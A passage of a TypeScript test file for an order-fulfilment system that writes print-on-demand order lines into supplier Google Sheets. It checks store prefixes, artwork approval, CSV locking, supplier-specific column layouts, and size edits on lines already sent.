    expect(r.results[0]).toMatchObject({ status: 'FAILED', message: expect.stringContaining('không có quyền ghi') })
    expect((await line(o.id)).exportedAt).toBeNull()
  })

  it('runs one send at a time for a supplier', async () => {
    const o = await makeOrder()
    const first = push([o.id])
    await expect(push([o.id])).rejects.toMatchObject({ code: 'BUSY' })
    await first
  })

  it('refuses when the channel is off', async () => {
    await setChannel({ enabled: false })
    const o = await makeOrder()
    await expect(push([o.id])).rejects.toMatchObject({ code: 'NO_CHANNEL' })
  })
})

describe('an order carries its own store prefix', () => {
  it('a prefixed order of each store enters the sheet', async () => {
    const sh = await makeOrder()
    const remi = await makeOrder({ shop: REMINISO_SHOP })
    expect(remi.number).toMatch(/^#REMI\d+$/)
    const r = await push([sh.id, remi.id])
    expect(r.results.map(x => [x.lineKey, x.status]).sort()).toEqual([[sh.key, 'WRITTEN'], [remi.key, 'WRITTEN']].sort())
  })

  it('an order named #1001 of the REMI store is BLOCKED naming the store and its prefix, and the rest still goes', async () => {
    const bare = await makeOrder({ shop: REMINISO_SHOP, code: '1001' })
    const sh = await makeOrder()
    const r = await push([bare.id, sh.id])
    const blocked = r.results.find(x => x.orderNumber === '#1001')!
    expect(blocked).toMatchObject({ lineKey: '1001_1', status: 'BLOCKED' })
    expect(blocked.message).toContain(REMINISO_SHOP)
    expect(blocked.message).toContain('REMI')
    expect(r.results.find(x => x.lineKey === sh.key)).toMatchObject({ status: 'WRITTEN' })
    expect(writes[0].rows).toHaveLength(1)
    expect((await line(bare.id)).exportedAt).toBeNull()
    expect(await prisma.supplierSheetWrite.count({ where: { orderId: bare.id } })).toBe(0)
  })

  it('a store with no prefix keeps every one of its orders out of the sheet', async () => {
    const a = await makeOrder({ shop: NO_PREFIX_SHOP })
    const b = await makeOrder({ shop: NO_PREFIX_SHOP, code: '1002' })
    const r = await push([a.id, b.id])
    expect(r.results.map(x => x.status)).toEqual(['BLOCKED', 'BLOCKED'])
    for (const x of r.results) expect(x.message).toContain(NO_PREFIX_SHOP)
    expect(writes).toHaveLength(0)
  })
})

describe('the rest of the hub with the channel on', () => {
  it('shows the Sheet channel on the tab, and the preview counts what will go', async () => {
    const o = await makeOrder()
    const hub = await listHandoffHub({ q: o.number })
    expect(hub.tabs).toEqual([expect.objectContaining({ id: SUP, channel: 'SHEET', baseCostTotal: 39 })])
    expect(await previewSheetPush(SUP, [o.id])).toEqual({ supplierName: 'Jomall Test', tabName: expect.stringMatching(/^ORDER /), ready: 1, blocked: 0, lines: [{ lineKey: o.key, supplierSku: 'JM-HOODIE', sku: 'GAF', size: 'XL', color: '', customName: 'Allyssa', blocked: false, message: null }] })
  })

  it('previews and writes the edited production size/name to the actual sheet columns', async () => {
    const o = await makeOrder()
    const current = await prisma.supplierProduct.create({ data: { supplierId: SUP, sku: 'EDIT-S', baseSku: 'GAF', productName: 'Edited Hoodie', variant1Value: 'S', baseCost: 20 } })
    const large = await prisma.supplierProduct.create({ data: { supplierId: SUP, sku: 'EDIT-L', baseSku: 'GAF', productName: 'Edited Hoodie', variant1Value: 'L', baseCost: 22 } })
    await prisma.orderLine.updateMany({ where: { orderId: o.id }, data: { resolvedSupplierSku: current.sku, variantTitle: 'Orange / S / Unisex', variantOptions: JSON.stringify({ Color: 'Orange', Size: 'S', Style: 'Unisex' }) } })
    await prisma.designTask.update({ where: { taskKey: o.key }, data: { status: 'REVIEW' } })
    const actor = await prisma.appUser.findUniqueOrThrow({ where: { email: 'admin@sheet.test' } })
    await editLineProduction(o.key, { supplierProductId: large.id, customName: 'Marcie', reason: 'Customer requested Large / Marcie', revision: null }, actor)
    await prisma.designTask.update({ where: { taskKey: o.key }, data: { status: 'DONE' } })
    await prisma.orderLine.updateMany({ where: { orderId: o.id }, data: { designDriveLink: 'https://drive.google.com/drive/folders/approved-large-marcie' } })
    await prisma.designTask.update({ where: { taskKey: o.key }, data: { driveFolderUrl: 'https://drive.google.com/drive/folders/approved-large-marcie' } })
    await prisma.order.update({ where: { id: o.id }, data: { pipelineStatus: 'READY_TO_PRODUCTION', designReady: true } })
    expect((await previewSheetPush(SUP, [o.id])).lines).toEqual([{ lineKey: o.key, supplierSku: 'EDIT-L', sku: 'GAF', size: 'L', color: '', customName: 'Marcie', blocked: false, message: null }])
    expect((await push([o.id])).results[0].status).toBe('WRITTEN')
    const row = writes[0].rows[0].map(c => c ?? '')
    expect(rowOf(row, 'Size')).toBe('L')
    expect(rowOf(row, 'Custom Name')).toBe('Marcie')
  })

  it('closes the CSV routes for that supplier', async () => {
    const o = await makeOrder()
    await expect(handoffOrderCsv(o.id, null)).rejects.toMatchObject({ code: 'SHEET_ONLY' })
    const tmpl = await prisma.csvTemplate.create({ data: { supplierId: SUP, name: 'T', rowMode: 'PER_LINE', columns: JSON.stringify([{ header: 'Order', source: 'order.shopifyOrderNumber' }]) } })
    const res = await postExport(new NextRequest('http://x/api/fulfillment/export', { method: 'POST', body: JSON.stringify({ templateId: tmpl.id, preview: true }) }))
    expect(res.status).toBe(409)
    expect((await res.json()).code).toBe('SHEET_ONLY')
    await prisma.csvTemplate.delete({ where: { id: tmpl.id } })
  })

  describe('the lock on every CSV', () => {
    afterEach(() => setCsvLocked(false))

    it('locks a supplier with no sheet and no API, with no setting saved yet', async () => {
      await setChannel({ enabled: false })
      await prisma.appSetting.delete({ where: { key: CSV_OPEN_KEY } })
      const o = await makeOrder()
      const tmpl = await prisma.csvTemplate.create({ data: { supplierId: SUP, name: 'L', rowMode: 'PER_LINE', columns: JSON.stringify([{ header: 'Order', source: 'order.shopifyOrderNumber' }]) } })
      const res = await postExport(new NextRequest('http://x/api/fulfillment/export', { method: 'POST', body: JSON.stringify({ templateId: tmpl.id, markExported: true }) }))
      expect(res.status).toBe(409)
      expect((await res.json()).code).toBe('CSV_LOCKED')
      expect((await line(o.id)).exportedAt).toBeNull()
      await expect(handoffOrderCsv(o.id, null)).rejects.toMatchObject({ code: 'CSV_LOCKED' })
      expect((await prisma.order.findUniqueOrThrow({ where: { id: o.id } })).supplierHandoffAt).toBeNull()
      expect((await (await getExport()).json()).locked).toBe(true)

      await setCsvLocked(false)
      expect((await (await getExport()).json()).locked).toBe(false)
      expect(await handoffOrderCsv(o.id, null)).toMatchObject({ handedOff: { mode: 'CSV' }, csvLocked: false })
      await prisma.csvTemplate.delete({ where: { id: tmpl.id } })
    })

    it('tells the card, and leaves the sheet send working', async () => {
      await setCsvLocked(true)
      const o = await makeOrder()
      const hub = await listHandoffHub({ q: o.number })
      expect(hub.pending.find(c => c.order.id === o.id)?.state.csvLocked).toBe(true)
      expect((await push([o.id])).results[0].status).toBe('WRITTEN')
    })
  })

  it('needs a confirm and a signed-in user on the route', async () => {
    const url = 'http://x/api/design-studio/handoff/sheet'
    const body = (b: unknown) => ({ method: 'POST', body: JSON.stringify(b) })
    expect((await postSheet(new NextRequest(url, body({ confirm: true, supplierId: SUP })))).status).toBe(401)
    const signedIn = (b: unknown) => { const r = new NextRequest(url, body(b)); r.cookies.set(AUTH_COOKIE, adminToken); return r }
    expect((await postSheet(signedIn({ supplierId: SUP }))).status).toBe(400)
    const noSupplier = new NextRequest(url); noSupplier.cookies.set(AUTH_COOKIE, adminToken)
    expect((await getSheet(noSupplier)).status).toBe(400)
  })
})

describe('Gỗ 3D approved artwork', () => {
  const woodChannel = JSON.parse(fs.readFileSync('scripts/data/sheet-channel-go3d.json', 'utf8'))
  const headers: string[] = woodChannel.columns.map((c: { header: string }) => c.header)

  beforeEach(async () => {
    await prisma.supplier.update({ where: { id: SUP }, data: { code: '3' } })
    await setChannel({ ...woodChannel, enabled: true, spreadsheetId: SHEET })
    tabs = { '2026': [headers] }
    gridRows = { '2026': 200 }
  })

  afterEach(async () => {
    await prisma.supplier.update({ where: { id: SUP }, data: { code: 'jm_sheet' } })
  })

  it.each(['no-template', 'missing-cut', 'different-size'])('sends approved art with no mockup: %s', async geometry => {
    const o = await makeOrder({ preview: null })
    const l = await line(o.id)
    if (geometry !== 'no-template') {
      const template = await prisma.printTemplate.create({ data: {
        supplierId: SUP, name: `Wood ${geometry}`, widthPx: 2000, heightPx: 1000,
        areas: JSON.stringify(['Print', 'Cut'].map((name, i) => ({ name, x: i * 1000, y: 0, w: 1000, h: 1000, sizing: 'MATCH_PRINT_CUT' }))),
      } })
      const product = await prisma.supplierProduct.create({ data: { supplierId: SUP, sku: `WOOD-${seq}`, baseCost: 10, printTemplateId: template.id } })
      await prisma.orderLine.update({ where: { id: l.id }, data: { resolvedSupplierSku: product.sku } })
      for (const area of geometry === 'missing-cut' ? ['Print'] : ['Print', 'Cut']) {
        await prisma.designArtwork.create({ data: {
          orderId: o.id, shopifyLineId: l.shopifyLineId, printArea: area, version: 1,
          fileName: `${area}.png`, size: 1, mimeType: 'image/png', source: 'AUTO',
          widthPx: area === 'Print' ? 731 : 900, heightPx: 1254,
          storage: 'DRIVE', driveWebViewLink: `https://drive.google.com/file/d/wood-${seq}-${area}/view`,
        } })
      }
    }
    expect(await previewSheetPush(SUP, [o.id])).toMatchObject({ ready: 1, blocked: 0 })
    const card = (await listHandoffHub({ q: o.number })).pending.find(c => c.order.id === o.id)!
    expect(card.lines[0].wrongSizeAreas).toEqual([])
    expect((await push([o.id])).results).toEqual([expect.objectContaining({ lineKey: o.key, status: 'WRITTEN' })])
    expect(writes).toHaveLength(1)
    expect(writes[0].rows[0][headers.indexOf('Custom 2')]).toBe('https://drive.google.com/drive/folders/abc')
    expect(writes[0].rows[0][headers.indexOf('Mockup')] ?? '').toBe('')
    expect((await line(o.id)).exportedToSupplierId).toBe(SUP)
    expect((await push([o.id])).results).toEqual([])
    expect(writes).toHaveLength(1)
  })

  it('keeps unapproved artwork out of the sheet even with an old design link', async () => {
    const o = await makeOrder({ preview: null })
    await prisma.designTask.update({ where: { taskKey: o.key }, data: { status: 'REVIEW' } })
    expect(await previewSheetPush(SUP, [o.id])).toMatchObject({ ready: 0 })
    expect((await push([o.id])).results).toEqual([])
    expect(writes).toEqual([])
    expect((await line(o.id)).exportedAt).toBeNull()
  })
})

describe('NAZA: one ORDER tab, key column OrderNo, a TOTAL row after each batch', () => {
  const naza = JSON.parse(fs.readFileSync('scripts/data/sheet-channel-naza.json', 'utf8'))
  const NAZA_HEADERS = ['Date', 'OrderNo', 'Carrier', 'Order Status', 'Tracking ', 'Customer Name', 'Country', 'Province', 'City', 'Address', 'Phone number', 'Email', 'ZIP',
    'TaxNumber', 'TotalAmount', 'Currency', 'Variants', 'Product Name', 'NOTE', 'Quantity', 'Weight ( gram )', 'Image', 'ProductLink', 'SKU', 'ảnh mockup', 'Design']
  const cell = (row: (string | number | null)[], header: string) => row[NAZA_HEADERS.indexOf(header)]
  const totalRow = () => NAZA_HEADERS.map(h => (h === 'TaxNumber' ? 'TOTAL' : h === 'TotalAmount' ? '97,88' : ''))

  beforeEach(async () => {
    await prisma.supplier.update({ where: { id: SUP }, data: { code: 'n' } })
    await setChannel({ ...naza, enabled: true, spreadsheetId: SHEET })
    tabs = { ORDER: [NAZA_HEADERS, ['28/11/2026', '#SH9999', 'USPS', 'Shipped', '9214490424560103364755', 'Old Customer'], totalRow()] }
    gridRows = { ORDER: 200 }
  })

  afterEach(async () => {
    await prisma.supplier.update({ where: { id: SUP }, data: { code: 'jm_sheet' } })
  })

  it('writes below the TOTAL row, fills its own columns and leaves what NAZA fills alone', async () => {
    const o = await makeOrder()
    const r = await push([o.id])
    expect(r.tabName).toBe('ORDER')
    expect(r.results).toEqual([expect.objectContaining({ lineKey: o.key, status: 'WRITTEN', message: 'Hàng 4' })])
    const row = writes[0].rows[0]
    expect(cell(row, 'Date')).toBe('4/11/2026')
    expect(cell(row, 'OrderNo')).toBe(`#${o.key}`)
    expect(cell(row, 'Customer Name')).toBe('Sal Paint')
    expect(cell(row, 'Country')).toBe('US')
    expect(cell(row, 'Province')).toBe('CO')
    expect(cell(row, 'Address')).toBe('12 Main St, Apt 2')
    expect(cell(row, 'Email')).toBe('sal@example.com')
    expect(cell(row, 'Variants')).toBe('Pullover Hoodie / Orange / XL')
    expect(cell(row, 'Product Name')).toBe('Jeep Hoodie - Pullover Hoodie / Orange / XL')
    expect(cell(row, 'Quantity')).toBe(2)
    expect(cell(row, 'SKU')).toBe('JM-HOODIE')
    expect(cell(row, 'ProductLink')).toBe('https://cdn.shopify.com/s/files/preview.png')
    expect(cell(row, 'Design')).toBe('https://drive.google.com/drive/folders/abc')
    for (const h of ['Carrier', 'Order Status', 'Tracking ', 'TaxNumber', 'TotalAmount', 'Currency', 'Weight ( gram )', 'Image']) expect(cell(row, h)).toBeNull()
    expect(tabs.ORDER[2]).toEqual(totalRow())
    expect(requests).toEqual([])
    expect((await line(o.id)).exportedToSupplierId).toBe(SUP)
  })

  it('writes the supplier’s own code (API SKU) in SKU when the product row has one', async () => {
    await prisma.supplierProduct.updateMany({ where: { supplierId: SUP, sku: 'JM-HOODIE' }, data: { apiSku: 'yifu-shengdan0daidian' } })
    try {
      const o = await makeOrder()
      expect((await push([o.id])).results[0].status).toBe('WRITTEN')
      expect(cell(writes[0].rows[0], 'SKU')).toBe('yifu-shengdan0daidian')
    } finally {
      await prisma.supplierProduct.updateMany({ where: { supplierId: SUP, sku: 'JM-HOODIE' }, data: { apiSku: null } })
    }
  })

  it('an order staff already put in under its bare number is marked sent, not written again', async () => {
    const o = await makeOrder()
    tabs.ORDER.splice(2, 0, ['17/11/2026', o.number, 'USPS', 'Delivered', '9219790358939201235856'])
    expect((await push([o.id])).results).toEqual([expect.objectContaining({ lineKey: o.key, status: 'ALREADY' })])
    expect(writes).toEqual([])
    expect((await line(o.id)).exportedToSupplierId).toBe(SUP)
  })

  it('stops when NAZA renames its key column', async () => {
    tabs.ORDER[0] = NAZA_HEADERS.map(h => (h === 'OrderNo' ? 'Order No.' : h))
    const o = await makeOrder()
    await expect(push([o.id])).rejects.toThrow(/OrderNo/)
    expect(writes).toEqual([])
  })
})

describe('the rules a channel brings', () => {
  const rules = mango as SheetChannel

  it('writes the day as the channel says, in Vietnam time', () => {
    expect(sheetDate(new Date('2026-11-04T18:00:00Z'), rules.dateFormat)).toBe('CN_POD_MS-20261105')
    expect(sheetDate(new Date('2026-03-01T05:00:00Z'), rules.dateFormat)).toBe('CN_POD_MS-20260301')
    expect(sheetDate(new Date('2026-03-01T05:00:00Z'))).toBe('3/1/2026')
  })

  it('reads the colour out of a variant, not a size or a region', () => {
    expect(variantColor('40oz / Light Blue')).toBe('Light Blue')
    expect(variantColor('Black / 30 oz')).toBe('Black')
    expect(variantColor('US / 40oz')).toBe('')
    expect(variantColor('Tumbler Cup With Handle')).toBe('')
    expect(variantColor(null)).toBe('')
  })

  it('names a product the way the sheet does', () => {
    expect(sheetProduct(rules, { baseSku: 'C450', productName: '30OZ cup', variantTitle: 'US / 30oz' })).toEqual({ baseSku: 'C450-12', productName: '30OZ cup', color: 'White' })
    expect(sheetProduct(rules, { baseSku: 'C450', variantTitle: 'Black / 30 oz' })).toMatchObject({ baseSku: 'C450-6', color: 'Black' })
    expect(sheetProduct(rules, { baseSku: 'C450', variantTitle: 'Eraser Pink / 30oz' })).toMatchObject({ baseSku: 'C450-8', color: 'Eraser Pink' })
    expect(sheetProduct(rules, { baseSku: 'C450', variantTitle: 'Blue / 30oz' })).toMatchObject({ baseSku: 'C450', noCodeForColor: true })
    expect(sheetProduct(rules, { baseSku: 'TU20', variantTitle: '40oz / Brown' }).color).toBe('Brown')
    expect(sheetProduct(rules, { baseSku: 'BJ', productName: 'Adult', variantTitle: 'Adult / L' })).toEqual({ baseSku: 'BJ', productName: 'Varsity Jacket', color: 'DEFAULT' })
    expect(sheetProduct(rules, { baseSku: 'BTX ', productName: '3D T-shirt' }).baseSku).toBe('BTX')
  })

  it('takes the colour in the catalogue first, and reads no variant unless the product asks', () => {
    expect(sheetProduct(rules, { baseSku: 'TU20', color: 'Pink', variantTitle: '40oz / Brown' }).color).toBe('Pink')
    expect(sheetProduct(rules, { baseSku: 'WZIP', variantTitle: 'Fleece Zip Hoodie / Green / 2XL' }).color).toBe('DEFAULT')
  })

  it('leaves a channel with no rules as it was', () => {
    expect(sheetProduct(channel as SheetChannel, { baseSku: 'GAF', productName: '3D Hoodies' })).toEqual({ baseSku: 'GAF', productName: '3D Hoodies', color: '' })
    expect(sheetProduct(null, { baseSku: 'GAF' })).toEqual({ baseSku: 'GAF', productName: '', color: '' })
  })
})

describe('a sheet of one long tab: Mango', () => {
  const YESTERDAY = 'CN_POD_MS-20261103'
  const TODAY = 'CN_POD_MS-20261104'
  const cell = (row: (string | null)[], header: string) => row[MANGO_HEADERS.indexOf(header)]
  const fill = (rows: number, batch: string) => {
    for (let i = 0; i < rows; i++) tabs[MANGO_TAB].push([batch, `#OLD${i}`, `OLD${i}_1`])
  }

  beforeEach(async () => {
    tabs = { [MANGO_TAB]: [MANGO_HEADERS] }
    gridRows = { [MANGO_TAB]: 4125 }
    await setChannel({ ...mango, supplierCode: 'jm_sheet', enabled: true, spreadsheetId: SHEET })
  })

  it('fills its own columns, and leaves what the supplier fills alone', async () => {
    const o = await makeOrder()
    const r = await push([o.id])
    expect(r.tabName).toBe(MANGO_TAB)
    expect(r.results[0]).toMatchObject({ status: 'WRITTEN', message: 'Hàng 2' })
    const row = writes[0].rows[0]
    expect(cell(row, 'a')).toBe(TODAY)
    expect(cell(row, 'Order Number')).toBe(o.number)
    expect(cell(row, 'Order Vendor ')).toBe(o.key)
    expect(cell(row, 'SKU')).toBe('GAF')
    expect(cell(row, 'SKU Custom')).toBe('TN1-HOODIE-XL')
    expect(cell(row, 'Type')).toBe('3D Hoodies')
    expect(cell(row, 'Size')).toBe('XL')
    expect(cell(row, 'Color')).toBe('DEFAULT')
    expect(cell(row, 'Quantity')).toBe(2)
    expect(cell(row, 'design link')).toBe('https://drive.google.com/drive/folders/abc')
    for (const h of ['Customer Note', 'SKU COLOR']) expect(cell(row, h)).toBeNull()
    // The last column written is the design link: Price, total and Tracking belong to the supplier.
    expect(row.length).toBe(MANGO_HEADERS.indexOf('design link') + 1)
    expect((await line(o.id)).exportedToSupplierId).toBe(SUP)
  })

  it('goes past the green row after the last data: 4114 data, 4115 green, writes at 4116', async () => {
    fill(4113, YESTERDAY)
    colors[MANGO_TAB] = { 4115: { green: 1 } }
    const o = await makeOrder()
    expect((await push([o.id])).results[0].message).toBe('Hàng 4116')
    expect(requests).toEqual([])
  })

  it('stays under the rows of the same batch, with no green row', async () => {
    fill(40, TODAY)
    const o = await makeOrder()
    expect((await push([o.id])).results[0].message).toBe('Hàng 42')
    expect(requests).toEqual([])
  })

  it('adds a green row when a new batch code starts and none is there', async () => {
    fill(40, YESTERDAY)
    const o = await makeOrder()
    expect((await push([o.id])).results[0].message).toBe('Hàng 43')
    expect(colors[MANGO_TAB][42]).toEqual({ red: 0, green: 1, blue: 0 })
  })

  it('finds a line pasted either way round, and reads the one tab only once for that', async () => {
    const a = await makeOrder()
    const b = await makeOrder()
    tabs[MANGO_TAB].push([YESTERDAY, `#${a.key}`, a.code], [YESTERDAY, b.number, b.key])
    const calls = vi.mocked(fetch).mock.calls.length
    const r = await push([a.id, b.id])
    expect(r.results.map(x => x.status)).toEqual(['ALREADY', 'ALREADY'])
    expect(writes).toEqual([])
    const reads = vi.mocked(fetch).mock.calls.slice(calls).filter(c => decodeURIComponent(String(c[0])).includes('!1:100000'))
    expect(reads.length).toBe(1)
  })

  it('stops if a column of theirs is renamed', async () => {
    tabs[MANGO_TAB][0] = MANGO_HEADERS.map(h => (h === 'SKU Custom' ? 'SKU Khac' : h))
    const o = await makeOrder()
    await expect(push([o.id])).rejects.toMatchObject({ code: 'COLUMNS' })
    expect(writes).toEqual([])
    expect((await line(o.id)).exportedAt).toBeNull()
  })

  it('holds a line whose colour has no code, and sends it once the code is known', async () => {
    const coded = (codes: Record<string, string>) => setChannel({ ...mango, supplierCode: 'jm_sheet', enabled: true, spreadsheetId: SHEET, products: { GAF: { colorFromVariant: true, skuByColor: codes } } })
    await coded({ black: 'GAF-6' })
    const o = await makeOrder()
    const r = await push([o.id])
    expect(r.results).toEqual([expect.objectContaining({ lineKey: o.key, status: 'BLOCKED', message: expect.stringContaining('Orange') })])
    expect(writes).toEqual([])
    expect((await line(o.id)).exportedAt).toBeNull()

    await coded({ black: 'GAF-6', orange: 'GAF-9' })
    expect((await push([o.id])).results[0].status).toBe('WRITTEN')
    expect(cell(writes[0].rows[0], 'SKU')).toBe('GAF-9')
    expect(cell(writes[0].rows[0], 'Color')).toBe('Orange')
  })

  it('shows on the card what the sheet will get', async () => {
    const o = await makeOrder()
    const hub = await listHandoffHub({ q: o.number })
    expect(hub.pending.find(c => c.order.id === o.id)?.lines[0].send).toMatchObject({ sku: 'GAF', size: 'XL', color: 'DEFAULT' })
  })
})

describe('a line still in design beside a finished one', () => {
  const withOpenLine = async () => {
    const o = await makeOrder()
    const lineId = (await line(o.id)).shopifyLineId
    await prisma.orderLine.create({ data: {
      orderId: o.id, shopifyLineId: `${lineId}-open`, productTitle: 'Jeep Hoodie', variantTitle: 'Pullover Hoodie / Orange / L', qty: 1, linePosition: 2, unitPrice: 40, sku: 'TN1-HOODIE-L',
      resolvedSupplierId: SUP, resolvedSupplierSku: 'JM-HOODIE', resolvedBaseCost: 19.5, customized: true, shopifyProductType: 'AOP Product',
    } })
    await prisma.designTask.create({ data: { orderId: o.id, shopifyLineId: `${lineId}-open`, taskKey: `${o.code}_2`, status: 'NEW' } })
    await prisma.order.update({ where: { id: o.id }, data: { pipelineStatus: 'PENDING_DESIGN', designReady: false } })
    return { ...o, openLineId: `${lineId}-open` }
  }

  it('writes the finished line only, keeps the order in design, and writes the other once approved', async () => {
    const o = await withOpenLine()
    expect(await previewSheetPush(SUP, [o.id])).toMatchObject({ ready: 1, blocked: 0 })
    const first = await push([o.id])
    expect(first.results).toEqual([expect.objectContaining({ lineKey: o.key, status: 'WRITTEN' })])
    expect(writes[0].rows).toHaveLength(1)
    const lines = await prisma.orderLine.findMany({ where: { orderId: o.id }, orderBy: { linePosition: 'asc' } })
    expect(lines[0].exportedToSupplierId).toBe(SUP)
    expect(lines[1].exportedAt).toBeNull()
    expect(await prisma.order.findUniqueOrThrow({ where: { id: o.id } })).toMatchObject({ pipelineStatus: 'PENDING_DESIGN', exportedAt: null, supplierHandoffAt: null })
    expect((await push([o.id])).results).toEqual([])

    await prisma.orderLine.update({ where: { id: lines[1].id }, data: { designDriveLink: 'https://drive.google.com/drive/folders/later', previewCdnUrl: 'https://cdn.shopify.com/s/files/later.png' } })
    await prisma.designTask.update({ where: { taskKey: `${o.code}_2` }, data: { status: 'DONE', driveFolderUrl: 'https://drive.google.com/drive/folders/later' } })
    await prisma.order.update({ where: { id: o.id }, data: { pipelineStatus: 'READY_TO_PRODUCTION', designReady: true } })
    const second = await push([o.id])
    expect(second.results).toEqual([expect.objectContaining({ lineKey: `${o.code}_2`, status: 'WRITTEN' })])
    expect(await prisma.order.findUniqueOrThrow({ where: { id: o.id } })).toMatchObject({ pipelineStatus: 'EXPORTED', supplierHandoffMode: 'SHEET' })
  })

  it('a warning on the open line blocks nothing', async () => {
    const o = await withOpenLine()
    await prisma.orderLine.updateMany({ where: { orderId: o.id, shopifyLineId: o.openLineId }, data: { previewCdnUrl: null, imageUrl: null } })
    const r = await push([o.id])
    expect(r.results.map(x => x.status)).toEqual(['WRITTEN'])
  })
})

describe('a size change on a line the sheet no longer holds', () => {
  const SIZES = ['5XL', '6XL']
  const actorOf = async () => {
    const u = await prisma.appUser.findUniqueOrThrow({ where: { email: 'admin@sheet.test' } })
    return { id: u.id, name: 'Admin', role: 'ADMIN', permissions: DEFAULT_ROLE_PERMISSIONS.ADMIN }
  }
  const product = (size: string) => prisma.supplierProduct.upsert({
    where: { supplierId_sku: { supplierId: SUP, sku: `BJ-${size}` } }, update: {},
    create: { supplierId: SUP, sku: `BJ-${size}`, baseSku: 'BJ', productName: 'Varsity', variant1Value: size, baseCost: size === '6XL' ? 30 : 28 },
  })
  /** A 6XL jacket, beside a sibling line when asked, written to the sheet and reopened for a fix. */
  const sentJacket = async (opts: { sibling?: boolean; reopen?: boolean } = {}) => {
    for (const s of SIZES) await product(s)
    const o = await makeOrder()
    const jacket = await line(o.id)
    await prisma.orderLine.update({ where: { id: jacket.id }, data: { resolvedSupplierSku: 'BJ-6XL', variantTitle: 'Rav / Adult / 6XL', variantOptions: JSON.stringify({ House: 'Rav', Type: 'Adult', Size: '6XL' }) } })
    if (opts.sibling) {
      await prisma.orderLine.create({ data: {
        orderId: o.id, shopifyLineId: `${jacket.shopifyLineId}-socks`, productTitle: 'Jeep Hoodie', variantTitle: 'Orange / L', qty: 1, linePosition: 2, unitPrice: 20, sku: 'TN1-HOODIE-L',
        resolvedSupplierId: SUP, resolvedSupplierSku: 'JM-HOODIE', customized: false, shopifyProductType: 'AOP Product', previewCdnUrl: 'https://cdn.shopify.com/s/files/s.png', designDriveLink: 'https://drive.google.com/drive/folders/socks',
      } })
      await prisma.designTask.create({ data: { orderId: o.id, shopifyLineId: `${jacket.shopifyLineId}-socks`, taskKey: `${o.code}_2`, status: 'DONE', driveFolderUrl: 'https://drive.google.com/drive/folders/socks' } })
    }
    expect((await push([o.id])).results.every(r => r.status === 'WRITTEN')).toBe(true)
    if (opts.reopen !== false) await reopenLineForFix(jacket.id, await actorOf(), { reason: 'Khách yêu cầu sửa', note: 'khách nhận 5XL' })
    return { ...o, lineId: jacket.id }
  }
  const dropRow = (key: string) => { tabs[TAB] = tabs[TAB].map(r => (r[1] === `#${key}` ? [] : r)) }
  const to5XL = async (key: string) => editLineProduction(key, { supplierProductId: (await product('5XL')).id, reason: 'Xưởng hết 6XL, khách nhận 5XL', revision: null }, await actorOf())
  const untouched = async (id: string) => {
    expect(await line(id)).toMatchObject({ resolvedSupplierSku: 'BJ-6XL', exportedToSupplierId: SUP, productionOverrideJson: null })
    expect(await prisma.supplierSheetWrite.count({ where: { orderId: id, status: 'WRITTEN' } })).toBeGreaterThan(0)
  }

  it('changes the size, drops the old send, and the next send writes the new size', async () => {
    const o = await sentJacket()
    dropRow(o.key)
    expect((await productionEditView(o.key)).editable).toBe(true)
    await to5XL(o.key)
    expect(await line(o.id)).toMatchObject({ resolvedSupplierSku: 'BJ-5XL', variantTitle: 'Rav / Adult / 5XL', exportedAt: null, exportedToSupplierId: null })
    expect(await prisma.order.findUniqueOrThrow({ where: { id: o.id } })).toMatchObject({ pipelineStatus: 'PENDING_DESIGN', designReady: false, exportedAt: null, supplierHandoffAt: null, supplierHandoffMode: null })
    expect((await prisma.supplierSheetWrite.findMany({ where: { orderId: o.id } })).map(w => w.status)).toEqual(['DECLINED'])
    expect(await prisma.designTaskEvent.count({ where: { task: { taskKey: o.key }, message: { contains: 'không còn trong sheet' } } })).toBe(1)

    await prisma.orderLine.updateMany({ where: { orderId: o.id }, data: { designDriveLink: 'https://drive.google.com/drive/folders/five' } })
    await prisma.designTask.update({ where: { taskKey: o.key }, data: { status: 'DONE', driveFolderUrl: 'https://drive.google.com/drive/folders/five' } })
    await prisma.order.update({ where: { id: o.id }, data: { pipelineStatus: 'READY_TO_PRODUCTION', designReady: true } })
    expect((await push([o.id])).results).toEqual([expect.objectContaining({ lineKey: o.key, status: 'WRITTEN' })])
    expect(rowOf(writes[1].rows[0].map(c => c ?? ''), 'Size')).toBe('5XL')
  })

  it('refuses while the row is still in the sheet, and changes nothing', async () => {
    const o = await sentJacket()
    await expect(to5XL(o.key)).rejects.toMatchObject({ status: 409, message: expect.stringContaining('còn nằm trong sheet') })
    await untouched(o.id)
  })

  it('finds the row in another tab of the channel', async () => {
    const o = await sentJacket()
    dropRow(o.key)
    const now = tabNameFor(channel.tabPattern, new Date())
    tabs[now] = [HEADERS, ['12/1/2026', `#${o.key}`, o.code]]
    gridRows[now] = 200
    await expect(to5XL(o.key)).rejects.toMatchObject({ status: 409 })
    await untouched(o.id)
  })

  it('keeps a sent sibling sent, and the order’s hand-off with it', async () => {
    const o = await sentJacket({ sibling: true })
    dropRow(o.key)
    await to5XL(o.key)
    const [jacket, socks] = await prisma.orderLine.findMany({ where: { orderId: o.id }, orderBy: { linePosition: 'asc' } })
    expect(jacket).toMatchObject({ resolvedSupplierSku: 'BJ-5XL', exportedAt: null })
    expect(socks.exportedToSupplierId).toBe(SUP)
    expect(await prisma.order.findUniqueOrThrow({ where: { id: o.id } })).toMatchObject({ pipelineStatus: 'PENDING_DESIGN', supplierHandoffMode: 'SHEET' })
    expect((await prisma.supplierSheetWrite.findFirstOrThrow({ where: { orderId: o.id, lineKey: `${o.code}_2` } })).status).toBe('WRITTEN')
    // A wrong pick can be corrected: the old hand-off no longer speaks for this line.
    expect((await productionEditView(o.key)).editable).toBe(true)

    await prisma.orderLine.update({ where: { id: jacket.id }, data: { designDriveLink: 'https://drive.google.com/drive/folders/five' } })
    await prisma.designTask.update({ where: { taskKey: o.key }, data: { status: 'DONE', driveFolderUrl: 'https://drive.google.com/drive/folders/five' } })
    await prisma.order.update({ where: { id: o.id }, data: { pipelineStatus: 'READY_TO_PRODUCTION', designReady: true } })
    expect((await push([o.id])).results).toEqual([expect.objectContaining({ lineKey: o.key, status: 'WRITTEN' })])
  })

  it('refuses a line with a parcel of its own', async () => {
    const o = await sentJacket()
    dropRow(o.key)
    await prisma.shipment.create({ data: { orderId: o.id, projectId: PROJECT, lineKey: o.key, trackingNumber: 'UL1YP' } })
    expect((await productionEditView(o.key)).editable).toBe(false)
    await expect(to5XL(o.key)).rejects.toMatchObject({ status: 409, message: expect.stringContaining('UL1YP') })
    await untouched(o.id)
  })

  it('refuses an approved line: it has to be reopened first', async () => {
    const o = await sentJacket({ reopen: false })
    dropRow(o.key)
